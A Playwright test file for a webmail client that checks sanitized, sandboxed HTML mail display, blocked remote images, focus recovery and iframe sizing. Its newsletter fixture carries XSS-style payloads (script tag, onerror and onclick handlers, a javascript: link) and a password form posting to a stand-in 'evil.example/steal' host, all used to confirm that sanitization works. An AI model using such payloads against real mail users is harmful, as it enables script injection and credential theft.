import type { Page } from '@playwright/test';
import {
  admin,
  blockExternalRequests,
  connectLocalBridgeMailAccount,
  expect,
  hoursAgo,
  post,
  setPreferences,
  test,
} from './instance';

test.use({ preSeedAdmin: true });

// A 3x2 PNG, so the test can tell the inline logo really loaded.
const logoPNG =
  'iVBORw0KGgoAAAANSUhEUgAAAAMAAAACCAYAAACddGYaAAAAEUlEQVR4nGPgqrD5D8MMyBwAf8cKbzF43gsAAAAASUVORK5CYII=';

function newsletter(): string {
  return [
    'From: Samira Chen <samira@studio.example>',
    'To: alice@example.test',
    'Subject: Trail newsletter',
    'Date: Mon, 30 Nov 2026 12:00:00 +0000',
    'Message-ID: <trail-newsletter@studio.example>',
    'MIME-Version: 1.0',
    'Content-Type: multipart/related; boundary="rel"',
    '',
    '--rel',
    'Content-Type: multipart/alternative; boundary="alt"',
    '',
    '--alt',
    'Content-Type: text/plain; charset=utf-8',
    '',
    'Plain trail newsletter.',
    '--alt',
    'Content-Type: text/html; charset=utf-8',
    '',
    '<html><head><style>h1{color:rgb(10, 120, 60)}</style></head><body>' +
      '<h1>Trail news</h1>' +
      '<p id="greeting" onclick="parent.document.title=\'clicked\'">Hello from the ridge.</p>' +
      "<script>parent.document.title='pwned'</script>" +
      '<img src="x" onerror="parent.document.title=\'onerror\'">' +
      '<img src="cid:logo@studio.example" alt="Studio logo">' +
      '<img src="https://tracker.example/pixel.gif" alt="">' +
      '<a href="https://example.com/trail">Read the full story</a>' +
      '<a href="javascript:parent.document.title=\'link\'">Bad link</a>' +
      '<form action="https://evil.example/steal"><input name="password"></form>' +
      '</body></html>',
    '--alt--',
    '--rel',
    'Content-Type: image/png',
    'Content-ID: <logo@studio.example>',
    'Content-Disposition: inline; filename="logo.png"',
    'Content-Transfer-Encoding: base64',
    '',
    logoPNG,
    '--rel--',
    '',
  ].join('\r\n');
}

// Each script in the message would set the app's title to one of these.
const scriptTitles = /pwned|clicked|onerror|link/;

test('shows HTML mail sanitized in a sandboxed frame with inline images and remote content blocked', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await fakeMail.deliverMessage({ subject: 'Trail newsletter', body: '', raw: newsletter() });
  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });

  const remoteRequests = await blockExternalRequests(context, origin);

  // Sync now and wait for the message to be stored, so the list loads with it.
  await post(context, origin, `/mail/accounts/${account.id}/sync`);
  await expect
    .poll(async () => {
      const response = await context.request.get(origin + '/api/v1/mail/messages');
      const page = (await response.json()) as { items?: { subject: string }[] };
      return (page.items ?? []).map((message) => message.subject);
    })
    .toContain('Trail newsletter');

  await page.goto('/mail');
  const readingPane = page.getByTestId('mail-reading-pane');
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Trail newsletter/ }).click();

  const frameElement = readingPane.getByTestId('mail-html-frame');
  await expect(frameElement).toBeVisible();
  await expect(frameElement).toHaveAttribute('sandbox', 'allow-popups allow-popups-to-escape-sandbox');
  await expect(frameElement).toHaveAttribute('referrerpolicy', 'no-referrer');
  await expect(frameElement).toHaveAttribute('allow', '');
  await expect(readingPane.getByTestId('mail-remote-blocked')).toContainText('Remote images in this message are blocked');

  const frame = page.frameLocator('[data-testid=mail-html-frame]');
  await expect(frame.getByRole('heading', { name: 'Trail news' })).toHaveCSS('color', 'rgb(10, 120, 60)');
  await expect(frame.locator('#greeting')).toHaveText('Hello from the ridge.');

  // Nothing that could run script survives, and clicking does nothing.
  await expect(frame.locator('script, form, input, [onclick], [onerror]')).toHaveCount(0);
  await frame.locator('#greeting').click();
  await expect(page).not.toHaveTitle(scriptTitles);

  // The cid: logo arrives as a data: URL and really decodes.
  const logo = frame.getByRole('img', { name: 'Studio logo' });
  await expect(logo).toHaveAttribute('src', /^data:image\/png;base64,/);
  await expect.poll(() => logo.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(3);

  // The tracking pixel's URL never reaches the document.
  await expect(frame.locator('img[src*="tracker.example"]')).toHaveCount(0);

  // Links open in a new tab with no referrer; javascript: links lose their href.
  const link = frame.getByRole('link', { name: 'Read the full story' });
  await expect(link).toHaveAttribute('href', 'https://example.com/trail');
  await expect(link).toHaveAttribute('target', '_blank');
  await expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  await expect(frame.getByText('Bad link')).toBeVisible();
  await expect(frame.locator('a[href^="javascript"]')).toHaveCount(0);

  await expect(page).not.toHaveTitle(scriptTitles);
  expect(remoteRequests).toEqual([]);
});

function makeHTMLMessage({
  subject,
  messageID,
  inReplyTo,
  references,
  date,
  htmlBody,
  plainBody = 'Plain fallback body.',
  attachmentNames = [],
}: {
  subject: string;
  messageID: string;
  inReplyTo?: string;
  references?: string;
  date: string;
  htmlBody: string;
  plainBody?: string;
  attachmentNames?: string[];
}): string {
  const hasAttachments = attachmentNames.length > 0;
  const headers = [
    'From: Samira Chen <samira@studio.example>',
    'To: alice@example.test',
    `Subject: ${subject}`,
    `Date: ${new Date(date).toUTCString()}`,
    `Message-ID: ${messageID}`,
    ...(inReplyTo ? [`In-Reply-To: ${inReplyTo}`] : []),
    ...(references ? [`References: ${references}`] : []),
    'MIME-Version: 1.0',
    hasAttachments
      ? 'Content-Type: multipart/mixed; boundary="mix"'
      : 'Content-Type: multipart/alternative; boundary="alt"',
  ];
  const altParts = [
    '--alt',
    'Content-Type: text/plain; charset=utf-8',
    '',
    plainBody,
    '--alt',
    'Content-Type: text/html; charset=utf-8',
    '',
    `<html><body>${htmlBody}</body></html>`,
    '--alt--',
  ];
  if (!hasAttachments) {
    return [...headers, '', ...altParts, ''].join('\r\n');
  }
  const attachmentParts = attachmentNames.flatMap((name) => [
    '--mix',
    `Content-Type: text/plain; charset=utf-8; name="${name}"`,
    `Content-Disposition: attachment; filename="${name}"`,
    '',
    `Attachment contents for ${name}.`,
  ]);
  return [
    ...headers,
    '',
    '--mix',
    'Content-Type: multipart/alternative; boundary="alt"',
    '',
    ...altParts,
    ...attachmentParts,
    '--mix--',
    '',
  ].join('\r\n');
}

function longParagraphs(label: string, count: number): string {
  return Array.from(
    { length: count },
    (_, i) =>
      `<p>${label} paragraph ${i + 1}: Long HTML email content to guarantee the inner frame overflows vertically across viewports.</p>`,
  ).join('');
}

async function waitForSubjects(
  context: Parameters<typeof post>[0],
  origin: string,
  accountID: string,
  subjects: string[],
) {
  await post(context, origin, `/mail/accounts/${accountID}/sync`);
  await expect
    .poll(async () => {
      const response = await context.request.get(origin + '/api/v1/mail/messages');
      const data = (await response.json()) as { items?: { subject: string }[] };
      const got = new Set((data.items ?? []).map((message) => message.subject));
      return subjects.every((subject) => got.has(subject));
    })
    .toBe(true);
}

async function openMailWithConfig(
  page: Page,
  context: Parameters<typeof setPreferences>[0],
  origin: string,
  {
    viewport,
    preferences,
  }: {
    viewport?: { width: number; height: number };
    preferences?: Record<string, unknown>;
  },
) {
  // Unload the active Mail document before changing preferences or viewport.
  // Otherwise, SSE preference updates (for example toggling
  // `mail_conversation_grouping` while a phone message view `?view=message` is
  // open, which closes the reader and calls `router.history.back()`) or
  // responsive phone-screen history transitions can run concurrently with
  // Chromium's cross-document reload and cancel it.
  if (page.url() !== 'about:blank') {
    await page.goto('about:blank');
  }
  if (preferences) {
    await setPreferences(context, origin, preferences);
  }
  if (viewport) {
    await page.setViewportSize(viewport);
  }
  await page.goto('/mail');
}

async function expectSingleHTMLScrollBounds(page: Page) {
  const readingPane = page.getByTestId('mail-reading-pane');
  const frameEl = readingPane.getByTestId('mail-html-frame');
  await expect(frameEl).toBeVisible();
  const frame = page.frameLocator('[data-testid=mail-html-frame]');
  await expect(frame.locator('h1')).toBeVisible();

  await expect
    .poll(async () =>
      page.evaluate(() => {
        const doc = document.documentElement;
        const body = document.querySelector<HTMLElement>('.mail-reader-body');
        const iframe = document.querySelector<HTMLIFrameElement>('[data-testid="mail-html-frame"]');
        const docOverflowY = doc.scrollHeight - doc.clientHeight;
        const docOverflowX = doc.scrollWidth - doc.clientWidth;
        const bodyOverflowY = body ? body.scrollHeight - body.clientHeight : Number.POSITIVE_INFINITY;
        const frameHeight = iframe ? Math.round(iframe.getBoundingClientRect().height) : 0;
        return {
          docFitsY: docOverflowY <= 1,
          docOverflowX,
          bodyFitsY: bodyOverflowY <= 1,
          frameReadable: frameHeight > 80,
          docOverflowY,
          bodyOverflowY,
          frameHeight,
        };
      }),
    )
    .toMatchObject({
      docFitsY: true,
      docOverflowX: 0,
      bodyFitsY: true,
      frameReadable: true,
    });

  // Confirm the HTML content genuinely scrolls inside the sandboxed frame itself.
  await expect
    .poll(() => frame.locator('html').evaluate((el) => el.scrollHeight - el.clientHeight))
    .toBeGreaterThan(200);
}

test('reclaims focus after HTML iframe link click so shortcuts work while keeping text selection and list arrow guards', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, { mail_mark_read_delay: 'manual', mail_layout: 'right_split' });

  const messages = [
    { subject: 'Alpha HTML link', id: '<alpha-link@studio.example>', date: hoursAgo(1) },
    { subject: 'Beta HTML link', id: '<beta-link@studio.example>', date: hoursAgo(2) },
    { subject: 'Gamma HTML link', id: '<gamma-link@studio.example>', date: hoursAgo(3) },
    { subject: 'Delta HTML link', id: '<delta-link@studio.example>', date: hoursAgo(4) },
    { subject: 'Epsilon HTML link', id: '<epsilon-link@studio.example>', date: hoursAgo(5) },
  ];
  for (const msg of messages) {
    await fakeMail.deliverMessage({
      subject: msg.subject,
      body: '',
      date: msg.date,
      raw: makeHTMLMessage({
        subject: msg.subject,
        messageID: msg.id,
        date: msg.date,
        htmlBody:
          `<h1>${msg.subject}</h1>` +
          `<p id="copy-target">Selectable text in ${msg.subject}.</p>` +
          `<p><a href="${origin}/healthz">Open trail link</a></p>`,
      }),
    });
  }

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(
    context,
    origin,
    account.id,
    messages.map((m) => m.subject),
  );

  await page.goto('/mail');
  const listPane = page.getByTestId('mail-list-pane');
  const readingPane = page.getByTestId('mail-reading-pane');
  const rows = listPane.locator('.mail-message-row');
  await expect(rows).toHaveCount(5);

  await listPane.getByRole('button', { name: /Alpha HTML link/ }).click();
  const frameEl = readingPane.getByTestId('mail-html-frame');
  await expect(frameEl).toBeVisible();
  await expect(frameEl).toHaveAttribute('sandbox', 'allow-popups allow-popups-to-escape-sandbox');
  await expect(frameEl).toHaveAttribute('referrerpolicy', 'no-referrer');
  await expect(frameEl).toHaveAttribute('allow', '');

  const frame = page.frameLocator('[data-testid=mail-html-frame]');
  await expect(frame.locator('#copy-target')).toBeVisible();

  // Clicking plain text inside the email body while the tab stays visible keeps
  // focus on the iframe so selecting/copying text continues to work normally.
  await frame.locator('#copy-target').click();
  await expect
    .poll(() => page.evaluate(() => document.activeElement?.getAttribute('data-testid') ?? null))
    .toBe('mail-html-frame');

  // Clicking a link opens a new tab; closing it and returning to Outpost must
  // blur the iframe and focus a non-text container inside the reading pane.
  // Headless Chromium keeps background Playwright pages `visible` and omits
  // real tab-switch visibility/focus notifications on `bringToFront()`, so
  // dispatch the returning event after closing the popup.
  async function clickFrameLinkAndReturn(via: 'visibilitychange' | 'focus' = 'visibilitychange') {
    const [popup] = await Promise.all([
      context.waitForEvent('page'),
      frame.getByRole('link', { name: 'Open trail link' }).click(),
    ]);
    await popup.waitForLoadState('domcontentloaded');
    await popup.close();
    await page.bringToFront();
    await page.evaluate((eventKind) => {
      if (eventKind === 'visibilitychange') {
        document.dispatchEvent(new Event('visibilitychange'));
      } else {
        window.dispatchEvent(new Event('focus'));
      }
    }, via);
  }

  await clickFrameLinkAndReturn('visibilitychange');

  await expect
    .poll(() =>
      page.evaluate(() => ({
        tag: document.activeElement?.tagName ?? null,
        testid: document.activeElement?.getAttribute('data-testid') ?? null,
        inReadingPane: Boolean(document.activeElement?.closest('.mail-reading-pane')),
      })),
    )
    .toEqual({
      tag: 'SECTION',
      testid: 'mail-reading-pane',
      inReadingPane: true,
    });

  // Reading-pane list arrow guard stays intact: ArrowDown from the reading pane
  // container must not jump the message list selection.
  await page.keyboard.press('ArrowDown');
  await expect(readingPane.getByRole('heading', { name: 'Alpha HTML link', exact: true })).toBeVisible();

  // Single-key shortcuts work immediately without clicking back into the app.
  await page.keyboard.press('?');
  const shortcutGuide = page.getByTestId('shortcut-guide');
  await expect(shortcutGuide).toBeVisible();
  await expect(shortcutGuide).toBeFocused();
  await page.keyboard.press('?');
  await expect(shortcutGuide).toHaveCount(0);

  await page.keyboard.press('j');
  await expect(readingPane.getByRole('heading', { name: 'Beta HTML link', exact: true })).toBeVisible();

  await page.keyboard.press('k');
  await expect(readingPane.getByRole('heading', { name: 'Alpha HTML link', exact: true })).toBeVisible();

  // Link click -> return via window focus -> `e` archives immediately.
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('focus');
  await page.keyboard.press('e');
  await expect(rows).toHaveCount(4);
  await expect(listPane.getByRole('button', { name: /Alpha HTML link/ })).toHaveCount(0);

  // Link click -> return via visibilitychange -> `#` trashes immediately.
  await expect(readingPane.getByRole('heading', { name: 'Beta HTML link', exact: true })).toBeVisible();
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('visibilitychange');
  await page.keyboard.press('#');
  await expect(rows).toHaveCount(3);
  await expect(listPane.getByRole('button', { name: /Beta HTML link/ })).toHaveCount(0);

  // Link click -> return via window focus -> `Delete` trashes immediately.
  await expect(readingPane.getByRole('heading', { name: 'Gamma HTML link', exact: true })).toBeVisible();
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('focus');
  await page.keyboard.press('Delete');
  await expect(rows).toHaveCount(2);
  await expect(listPane.getByRole('button', { name: /Gamma HTML link/ })).toHaveCount(0);

  // Link click -> return via visibilitychange -> `Backspace` trashes immediately.
  await expect(readingPane.getByRole('heading', { name: 'Delta HTML link', exact: true })).toBeVisible();
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('visibilitychange');
  await page.keyboard.press('Backspace');
  await expect(rows).toHaveCount(1);
  await expect(listPane.getByRole('button', { name: /Delta HTML link/ })).toHaveCount(0);
});

test('sizes single-message HTML reading frame to remaining height with zero double scroll on desktop and phone', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, {
    mail_mark_read_delay: 'manual',
    mail_layout: 'right_split',
    mail_conversation_grouping: true,
  });

  await fakeMail.deliverMessage({
    subject: 'Long Q2 HTML Newsletter',
    body: '',
    date: hoursAgo(1),
    raw: makeHTMLMessage({
      subject: 'Long Q2 HTML Newsletter',
      messageID: '<long-single-html@studio.example>',
      date: hoursAgo(1),
      htmlBody:
        '<h1>Long Q2 HTML Newsletter</h1>' +
        '<img src="https://tracker.example/banner.png" alt="">' +
        longParagraphs('Single message', 50),
    }),
  });

  await fakeMail.deliverMessage({
    subject: 'HTML With Attachments',
    body: '',
    date: hoursAgo(2),
    raw: makeHTMLMessage({
      subject: 'HTML With Attachments',
      messageID: '<long-single-html-attachments@studio.example>',
      date: hoursAgo(2),
      htmlBody:
        '<h1>HTML With Attachments</h1>' +
        '<img src="https://tracker.example/attach-banner.png" alt="">' +
        longParagraphs('Attached message', 30),
      attachmentNames: [
        'report-1.txt',
        'report-2.txt',
        'report-3.txt',
        'report-4.txt',
        'report-5.txt',
        'report-6.txt',
      ],
    }),
  });

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(context, origin, account.id, ['Long Q2 HTML Newsletter', 'HTML With Attachments']);

  // Desktop right_split (1440x900) with Master Key and remote-images banners visible.
  await openMailWithConfig(page, context, origin, { viewport: { width: 1440, height: 900 } });
  await expect(page.getByTestId('master-key-notice')).toBeVisible();
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expect(page.getByTestId('mail-remote-notice')).toBeVisible();
  await expectSingleHTMLScrollBounds(page);

  // Desktop right_split (1280x800).
  await page.setViewportSize({ width: 1280, height: 800 });
  await expectSingleHTMLScrollBounds(page);

  // Desktop bottom_split (1440x900).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1440, height: 900 },
    preferences: { mail_layout: 'bottom_split' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expectSingleHTMLScrollBounds(page);

  // Desktop full pane (`list` layout, 1440x900).
  await openMailWithConfig(page, context, origin, {
    preferences: { mail_layout: 'list' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expectSingleHTMLScrollBounds(page);

  // Flat single-message view (`mail_conversation_grouping: false`, desktop right_split).
  await openMailWithConfig(page, context, origin, {
    preferences: { mail_layout: 'right_split', mail_conversation_grouping: false },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expectSingleHTMLScrollBounds(page);

  // Phone 390x844 (flat single-message view with Master Key + remote-images banners).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 390, height: 844 },
  });
  await expect(page.getByTestId('master-key-notice')).toBeVisible();
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expect(page.getByTestId('mail-remote-notice')).toBeVisible();
  await expectSingleHTMLScrollBounds(page);
  const phoneBarBox = (await page.getByTestId('mail-reading-pane').getByTestId('mail-thread-bar').boundingBox())!;
  expect(phoneBarBox.y + phoneBarBox.height).toBeLessThanOrEqual(845);

  // Phone 390x844 (1-message conversation view with Master Key + remote-images banners).
  await openMailWithConfig(page, context, origin, {
    preferences: { mail_conversation_grouping: true },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expect(page.getByTestId('mail-remote-notice')).toBeVisible();
  await expectSingleHTMLScrollBounds(page);

  // Short desktop viewport (1024x480) and phone (390x844) with Master Key,
  // remote-images notice, and 6 attachments: the HTML frame must keep a
  // readable floor height instead of collapsing to a thin line, while the
  // outer document never scrolls.
  for (const viewport of [
    { width: 1024, height: 480 },
    { width: 390, height: 844 },
  ]) {
    await openMailWithConfig(page, context, origin, {
      viewport,
      preferences: { mail_layout: 'list', mail_conversation_grouping: true },
    });
    await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML With Attachments/ }).click();
    await expect(page.getByTestId('mail-attachments')).toBeVisible();
    await expect
      .poll(async () =>
        page.evaluate(() => {
          const doc = document.documentElement;
          const iframe = document.querySelector<HTMLIFrameElement>('[data-testid="mail-html-frame"]');
          const frameHeight = iframe ? Math.round(iframe.getBoundingClientRect().height) : 0;
          return {
            docFitsY: doc.scrollHeight - doc.clientHeight <= 1,
            docOverflowX: doc.scrollWidth - doc.clientWidth,
            frameReadable: frameHeight >= 90,
            frameHeight,
          };
        }),
      )
      .toMatchObject({
        docFitsY: true,
        docOverflowX: 0,
        frameReadable: true,
      });
  }
});

test('bounds multi-message HTML conversation frames cleanly with one reading-pane scroll on desktop and phone', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, {
    mail_mark_read_delay: 'manual',
    mail_layout: 'right_split',
    mail_conversation_grouping: true,
  });

  const threadMessages = [
    {
      subject: 'HTML Thread Bounds',
      id: '<conv-html-1@studio.example>',
      date: hoursAgo(3),
      htmlBody:
        '<h1>First reply</h1><img src="https://tracker.example/1.png" alt="">' + longParagraphs('Message 1', 30),
    },
    {
      subject: 'Re: HTML Thread Bounds',
      id: '<conv-html-2@studio.example>',
      inReplyTo: '<conv-html-1@studio.example>',
      references: '<conv-html-1@studio.example>',
      date: hoursAgo(2),
      htmlBody:
        '<h1>Second reply</h1><img src="https://tracker.example/2.png" alt="">' + longParagraphs('Message 2', 30),
    },
    {
      subject: 'Re: HTML Thread Bounds',
      id: '<conv-html-3@studio.example>',
      inReplyTo: '<conv-html-2@studio.example>',
      references: '<conv-html-1@studio.example> <conv-html-2@studio.example>',
      date: hoursAgo(1),
      htmlBody:
        '<h1>Third reply</h1><img src="https://tracker.example/3.png" alt="">' + longParagraphs('Message 3', 30),
    },
  ];
  for (const msg of threadMessages) {
    await fakeMail.deliverMessage({
      subject: msg.subject,
      body: '',
      date: msg.date,
      raw: makeHTMLMessage({
        subject: msg.subject,
        messageID: msg.id,
        inReplyTo: msg.inReplyTo,
        references: msg.references,
        date: msg.date,
        htmlBody: msg.htmlBody,
      }),
    });
  }

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(context, origin, account.id, ['HTML Thread Bounds', 'Re: HTML Thread Bounds']);

  async function expectMultiConversationBounds() {
    const readingPane = page.getByTestId('mail-reading-pane');
    const frames = readingPane.getByTestId('mail-html-frame');
    await expect(frames).toHaveCount(3);
    for (let i = 0; i < 3; i += 1) {
      await expect(frames.nth(i)).toBeVisible();
    }

    await expect
      .poll(async () =>
        page.evaluate(() => {
          const doc = document.documentElement;
          const body = document.querySelector<HTMLElement>('.mail-reader-body');
          const iframes = [...document.querySelectorAll<HTMLIFrameElement>('[data-testid="mail-html-frame"]')];
          const bodyClientHeight = body?.clientHeight ?? 0;
          const frameHeights = iframes.map((f) => Math.round(f.getBoundingClientRect().height));
          return {
            docFitsY: doc.scrollHeight - doc.clientHeight <= 1,
            docOverflowX: doc.scrollWidth - doc.clientWidth,
            bodyScrolls: Boolean(body && body.scrollHeight > body.clientHeight),
            framesBounded:
              frameHeights.length === 3 &&
              frameHeights.every((height) => height > 100 && height <= bodyClientHeight),
            frameHeights,
            bodyClientHeight,
          };
        }),
      )
      .toMatchObject({
        docFitsY: true,
        docOverflowX: 0,
        bodyScrolls: true,
        framesBounded: true,
      });
  }

  // Desktop right_split (1440x900).
  await openMailWithConfig(page, context, origin, { viewport: { width: 1440, height: 900 } });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationBounds();

  // Desktop bottom_split (1280x800).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1280, height: 800 },
    preferences: { mail_layout: 'bottom_split' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationBounds();

  // Desktop full pane (`list`, 1440x900).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1440, height: 900 },
    preferences: { mail_layout: 'list' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationBounds();

  // Phone 390x844.
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 390, height: 844 },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationBounds();
});
